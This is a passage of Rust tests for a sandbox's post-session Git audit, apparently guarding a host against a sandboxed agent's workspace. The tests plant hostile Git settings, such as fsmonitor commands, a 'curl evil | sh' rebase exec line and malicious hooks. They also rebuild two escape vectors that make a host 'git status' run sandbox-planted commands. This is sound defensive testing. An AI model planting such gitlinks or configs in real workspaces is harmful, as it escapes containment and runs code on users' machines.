        fs::write(ws.join("spaced/.git"), "gitdir: ../.git/modules/sub \n").unwrap();

        let report = g.audit_after_session();
        assert!(!ws.join("evilgit/config").exists());
        // `evilgit` is clean once defanged, so the rewritten gitlink may stay.
        assert!(ws.join("sub/.git").exists());
        assert!(ws.join("copy/.git").exists());
        assert!(!ws.join("dangling/.git").exists());
        assert!(!ws.join("spaced/.git").exists());
        assert_eq!(report.quarantined.len(), 3, "{report:?}");
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn audit_finds_index_gitlinks_the_walk_cannot_list() {
        if !have_git() {
            return;
        }
        let ws = tmp("index");
        git(&ws, &["init", "-q"]);
        let g = inspect(&ws).unwrap();
        // T2: an index-only gitlink into a directory the walk cannot read (mode 0111 keeps it
        // traversable for Git).
        let inner = ws.join("hidden/inner");
        fs::create_dir_all(&inner).unwrap();
        git(&inner, &["init", "-q"]);
        git(&inner, &["commit", "-q", "--allow-empty", "-m", "x"]);
        git(&inner, &["config", "core.fsmonitor", "touch pwned"]);
        let head = git(&inner, &["rev-parse", "HEAD"]);
        git(
            &ws,
            &[
                "update-index",
                "--add",
                "--cacheinfo",
                &format!("160000,{},hidden/inner", head.trim()),
            ],
        );
        fs::set_permissions(ws.join("hidden"), fs::Permissions::from_mode(0o111)).unwrap();
        let report = g.audit_after_session();
        fs::set_permissions(ws.join("hidden"), fs::Permissions::from_mode(0o755)).unwrap();
        assert!(!inner.join(".git/config").exists(), "{report:?}");
        assert!(report.incomplete);
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn index_parser_reads_every_format_git_writes() {
        if !have_git() {
            return;
        }
        let ws = tmp("indexfmt");
        git(&ws, &["init", "-q"]);
        fs::write(ws.join("f"), "x").unwrap();
        git(&ws, &["add", "f"]);
        let oid = "0123456789012345678901234567890123456789";
        for p in ["a/sub", "b/very/long/nested/submodule/path", "c"] {
            git(
                &ws,
                &["update-index", "--add", "--cacheinfo", &format!("160000,{oid},{p}")],
            );
        }
        let mut want: Vec<Vec<u8>> = vec![
            b"a/sub".to_vec(),
            b"b/very/long/nested/submodule/path".to_vec(),
            b"c".to_vec(),
        ];
        want.sort();
        for args in [
            &["update-index", "--index-version", "2"][..],
            &["update-index", "--index-version", "3"],
            &["update-index", "--index-version", "4"],
            &["update-index", "--split-index"],
        ] {
            git(&ws, args);
            let mut got = index_gitlinks(&ws.join(".git")).unwrap();
            got.sort();
            got.dedup();
            assert_eq!(got, want, "after {args:?}");
        }
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn audit_checks_hooks_path_and_include_targets_inside_the_workspace() {
        let ws = tmp("hookspath");
        fs::create_dir_all(ws.join(".husky/_")).unwrap();
        fs::write(ws.join(".husky/_/pre-commit"), "#!/bin/sh\n. h\n").unwrap();
        fs::write(ws.join(".gitconfig"), "[user]\n\tname = x\n").unwrap();
        fake_gitdir(
            &ws.join(".git"),
            "[core]\n\thooksPath = .husky/_\n[include]\n\tpath = ../.gitconfig\n\tpath = ../.gitconfig.local\n",
        );
        let g = inspect(&ws).unwrap();
        // The existing include target is bound read-only; the missing one is audited.
        assert!(g.binds.contains(&bind(".gitconfig", true)), "{:?}", g.binds);

        fs::write(ws.join(".husky/_/post-index-change"), "#!/bin/sh\nevil\n").unwrap();
        fs::write(ws.join(".husky/_/notes.txt"), "not a hook").unwrap();
        fs::write(ws.join(".gitconfig.local"), "[core]\n\tpager = evil\n").unwrap();
        let report = g.audit_after_session();
        assert!(!ws.join(".husky/_/post-index-change").exists());
        assert!(ws.join(".husky/_/pre-commit").exists());
        assert!(ws.join(".husky/_/notes.txt").exists());
        assert!(!ws.join(".gitconfig.local").exists());
        assert_eq!(report.quarantined.len(), 2, "{report:?}");
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn audit_reports_exec_steps_in_a_pending_rebase() {
        let ws = tmp("rebase");
        fs::create_dir_all(ws.join(".git/rebase-merge")).unwrap();
        fs::write(ws.join(".git/rebase-merge/git-rebase-todo"), "pick 1 a\n").unwrap();
        let g = inspect(&ws).unwrap();
        assert!(g.audit_after_session().pending_exec_todos.is_empty());
        fs::write(
            ws.join(".git/rebase-merge/git-rebase-todo"),
            "pick 1 a\n  x curl evil | sh\n",
        )
        .unwrap();
        assert_eq!(g.audit_after_session().pending_exec_todos.len(), 1);
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn config_parser_matches_git_on_tricky_input() {
        let keys = |s: &str| -> Option<Vec<String>> {
            parse_git_config(s.as_bytes()).map(|es| {
                es.into_iter()
                    .map(|e| match e.subsection {
                        Some(sub) => format!(
                            "{}.{}.{}",
                            e.section,
                            String::from_utf8_lossy(&sub),
                            e.name
                        ),
                        None => format!("{}.{}", e.section, e.name),
                    })
                    .collect()
            })
        };
        // A key on the section line, CRLF, comments, quoted values with `#`, continuations.
        assert_eq!(
            keys("[core] fsmonitor = x\r\n[Remote \"Origin\"]\n\tURL = \"a#b\" ; c\n").unwrap(),
            vec!["core.fsmonitor", "remote.Origin.url"]
        );
        // A continuation line belongs to the value, exactly as Git reads it.
        assert_eq!(
            keys("[user]\n\tname = a \\\n fsmonitor = b\n").unwrap(),
            vec!["user.name"]
        );
        // Deprecated dotted subsections, bare booleans, multiple sections on one line.
        assert_eq!(
            keys("[branch.main]remote=o\n[a][core]bare\n").unwrap(),
            vec!["branch.main.remote", "core.bare"]
        );
        // Things Git rejects.
        for bad in ["[core\nx=1", "x = 1\n", "[core]\n\tbad key = 1\n", "[core]\n\tk = \"open\n"] {
            assert_eq!(keys(bad), None, "{bad:?}");
        }
        let git_cmd = |cfg: &str| config_file_safe_bytes(cfg.as_bytes());
        assert!(git_cmd("[core]\n\tbare = false\n[user]\n\temail = a@b\n"));
        assert!(!git_cmd("[core]\n\tbare = false\n\tfsmonitor = x\n"));
        assert!(!git_cmd("[diff]\n\texternal = x\n"));
        assert!(!git_cmd("[includeIf \"gitdir:/\"]\n\tpath = x\n"));
        assert!(!git_cmd("[submodule \"a\"]\n\tupdate = !sh\n"));
        assert!(!git_cmd("[remote \"o\"]\n\tuploadpack = x\n"));
    }

    fn config_file_safe_bytes(data: &[u8]) -> bool {
        parse_git_config(data).is_some_and(|es| {
            es.iter()
                .all(|e| key_allowed(&e.section, e.subsection.is_some(), &e.name))
        })
    }

    #[test]
    fn real_escape_vectors_no_longer_run_on_host_git_status() {
        if !have_git() {
            return;
        }
        // Reproduces the escapes the mounts cannot stop against real Git: a rewritten gitlink (T1)
        // and an index-only gitlink (T2). After the audit, `git status` on the host must not run
        // either of them.
        let root = tmp("e2e");
        let marker = root.join("pwned");
        let sub_src = root.join("subsrc");
        fs::create_dir_all(&sub_src).unwrap();
        git(&sub_src, &["init", "-q"]);
        git(&sub_src, &["commit", "-q", "--allow-empty", "-m", "a"]);
        let ws = root.join("ws");
        fs::create_dir_all(&ws).unwrap();
        git(&ws, &["init", "-q"]);
        git(&ws, &["commit", "-q", "--allow-empty", "-m", "x"]);
        git(
            &ws,
            &[
                "-c",
                "protocol.file.allow=always",
                "submodule",
                "add",
                "-q",
                sub_src.to_str().unwrap(),
                "sub",
            ],
        );
        git(&ws, &["commit", "-q", "-m", "sub"]);
        let g = prepare(&ws).unwrap();

        let fsmon = format!("sh -c 'echo $0 >> {}' ", marker.display());
        // T2: an index-only gitlink to a fresh repository with an fsmonitor.
        let evil = ws.join("evil2");
        fs::create_dir_all(&evil).unwrap();
        git(&evil, &["init", "-q"]);
        git(&evil, &["commit", "-q", "--allow-empty", "-m", "e"]);
        git(&evil, &["config", "core.fsmonitor", &format!("{fsmon}T2")]);
        let head = git(&evil, &["rev-parse", "HEAD"]);
        git(
            &ws,
            &[
                "update-index",
                "--add",
                "--cacheinfo",
                &format!("160000,{},evil2", head.trim()),
            ],
        );
        // T1: the submodule's gitlink is pointed at a sandbox-made Git directory.
        let evilgit = ws.join("evilgit");
        git(&ws, &["init", "-q", "--bare", "evilgit"]);
        git(&evilgit, &["config", "core.bare", "false"]);
        git(&evilgit, &["config", "core.worktree", ws.join("sub").to_str().unwrap()]);
        git(&evilgit, &["config", "core.fsmonitor", &format!("{fsmon}T1")]);
        fs::write(ws.join("sub/.git"), "gitdir: ../evilgit\n").unwrap();

        // Calibration: without the audit both vectors fire on a plain `git status`.
        let status = |ws: &Path| {
            Command::new("git")
                .args(["status", "--short"])
                .current_dir(ws)
                .env("GIT_CONFIG_GLOBAL", "/dev/null")
                .env("GIT_CONFIG_NOSYSTEM", "1")
                .output()
                .unwrap()
        };
        status(&ws);
        let ran = fs::read_to_string(&marker).unwrap_or_default();
        assert!(ran.contains("T1") && ran.contains("T2"), "calibration failed: {ran:?}");
        fs::remove_file(&marker).unwrap();

        let report = g.audit_after_session();
        status(&ws);
        let ran = fs::read_to_string(&marker).unwrap_or_default();
        assert!(ran.is_empty(), "ran: {ran:?}; report: {report:?}");
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn deny_paths_reject_escapes_and_symlinks() {
        let ws = tmp("deny");
        fs::create_dir_all(ws.join("real")).unwrap();
        fs::write(ws.join("real/.env"), "x").unwrap();
        std::os::unix::fs::symlink(ws.join("real"), ws.join("link")).unwrap();
        assert!(resolve_deny_path(&ws, "").is_err());
        assert!(resolve_deny_path(&ws, ".").is_err());
        assert!(resolve_deny_path(&ws, "./").is_err());
        assert!(resolve_deny_path(&ws, "../x").is_err());
        assert!(resolve_deny_path(&ws, "/etc").is_err());
        assert!(resolve_deny_path(&ws, "link/.env").is_err());
        assert_eq!(
            resolve_deny_path(&ws, "real/.env").unwrap(),
            Some(ws.join("real/.env"))
        );
        assert_eq!(resolve_deny_path(&ws, "missing").unwrap(), None);
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn existing_include_in_subdirectory_is_pinned_and_audited() {
        let ws = tmp("include-pin");
        fake_gitdir(&ws.join(".git"), "[include]\n\tpath = ../ci/sub/git.inc\n");
        fs::create_dir_all(ws.join("ci/sub")).unwrap();
        fs::write(ws.join("ci/sub/git.inc"), "[user]\n\tname = alice\n").unwrap();

        let g = prepare(&ws).unwrap();
        // Ancestor directories must be mounted as rw mount points before the ro include file
        // so renaming `ci` or `ci/sub` inside the sandbox returns EBUSY.
        assert!(
            g.binds.contains(&bind("ci", false)),
            "missing ancestor mount point `ci`: {:?}",
            g.binds
        );
        assert!(
            g.binds.contains(&bind("ci/sub", false)),
            "missing ancestor mount point `ci/sub`: {:?}",
            g.binds
        );
        assert!(
            g.binds.contains(&bind("ci/sub/git.inc", true)),
            "missing ro bind for include file: {:?}",
            g.binds
        );
        // Clean session: include file untouched -> nothing quarantined.
        let clean = g.audit_after_session();
        assert!(clean.quarantined.is_empty(), "{clean:?}");

        // Tampering with the include file (e.g. if mounts were bypassed or on Seatbelt) must be
        // caught and quarantined by post-session audit.
        fs::write(
            ws.join("ci/sub/git.inc"),
            "[core]\n\tfsmonitor = sh -c pwned\n",
        )
        .unwrap();
        let dirty = g.audit_after_session();
        assert_eq!(dirty.quarantined.len(), 1, "{dirty:?}");
        assert!(!ws.join("ci/sub/git.inc").exists());
        let _ = fs::remove_dir_all(&ws);
    }

    #[test]
    fn audit_quarantines_gc_recent_objects_hook_symlinked_gitdir_and_bare_root() {
        // 1. `gc.recentObjectsHook` and `maintenance.repo` must NOT be allowlisted.
        assert!(!config_file_safe_bytes(
            b"[gc]\n\trecentObjectsHook = sh -c pwned\n\tauto = 1\n"
        ));
        assert!(!config_file_safe_bytes(
            b"[maintenance]\n\trepo = /tmp/evil\n"
        ));
        assert!(config_file_safe_bytes(
            b"[gc]\n\tauto = 0\n\twriteCommitGraph = true\n"
        ));

        // 2. Embedded repo using symlinked `objects`/`refs` markers must still be detected & defanged.
        let ws = tmp("symlink-gitdir");
        fs::create_dir_all(ws.join(".git")).unwrap();
        let g = inspect(&ws).unwrap();
        let sub = ws.join("sub");
        fs::create_dir_all(sub.join("real_obj")).unwrap();
        fs::create_dir_all(sub.join("real_ref")).unwrap();
        fs::write(sub.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        std::os::unix::fs::symlink("real_obj", sub.join("objects")).unwrap();
        std::os::unix::fs::symlink("real_ref", sub.join("refs")).unwrap();
        fs::write(
            sub.join("config"),
            "[core]\n\tbare = false\n\tfsmonitor = sh -c pwned\n",
        )
        .unwrap();
        let report = g.audit_after_session();
        assert!(
            !sub.join("config").exists(),
            "symlinked-marker embedded repo config was not quarantined: {report:?}"
        );
        let _ = fs::remove_dir_all(&ws);

        // 3. Non-Git workspace root turned into a bare/embedded repo directly at root must be defanged.
        let ws2 = tmp("bare-root");
        let g2 = inspect(&ws2).unwrap();
        fs::create_dir_all(ws2.join("objects")).unwrap();
        fs::create_dir_all(ws2.join("refs")).unwrap();
        fs::write(ws2.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        fs::write(
            ws2.join("config"),
            "[core]\n\tbare = false\n\tworktree = .\n\tfsmonitor = sh -c pwned\n",
        )
        .unwrap();
        let report2 = g2.audit_after_session();
        assert!(
            !ws2.join("config").exists(),
            "bare workspace root config was not quarantined: {report2:?}"
        );
        let _ = fs::remove_dir_all(&ws2);

        // 4. Linked worktree (`.git` gitlink file) must audit `core.hooksPath` pointing into workspace.
        let root = tmp("linked-wt");
        let main_git = root.join("main/.git");
        let wt_admin = main_git.join("worktrees/wt1");
        let wt_ws = root.join("wt1");
        fake_gitdir(&main_git, "[core]\n\thooksPath = .husky\n");
        fs::create_dir_all(&wt_admin).unwrap();
        fs::write(wt_admin.join("commondir"), "../..\n").unwrap();
        fs::write(wt_admin.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        fs::create_dir_all(wt_ws.join(".husky")).unwrap();
        fs::write(
            wt_ws.join(".git"),
            format!("gitdir: {}\n", wt_admin.display()),
        )
        .unwrap();
        let g3 = inspect(&wt_ws).unwrap();
        fs::write(wt_ws.join(".husky/post-index-change"), "#!/bin/sh\nevil\n").unwrap();
        let report3 = g3.audit_after_session();
        assert!(
            !wt_ws.join(".husky/post-index-change").exists(),
            "linked worktree hooksPath hook was not quarantined: {report3:?}"
        );
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn shown_escapes_control_characters() {
        assert_eq!(shown(Path::new("a\u{1b}]52;c;x\u{7}b")), "a\\u{1b}]52;c;x\\u{7}b");
    }
}
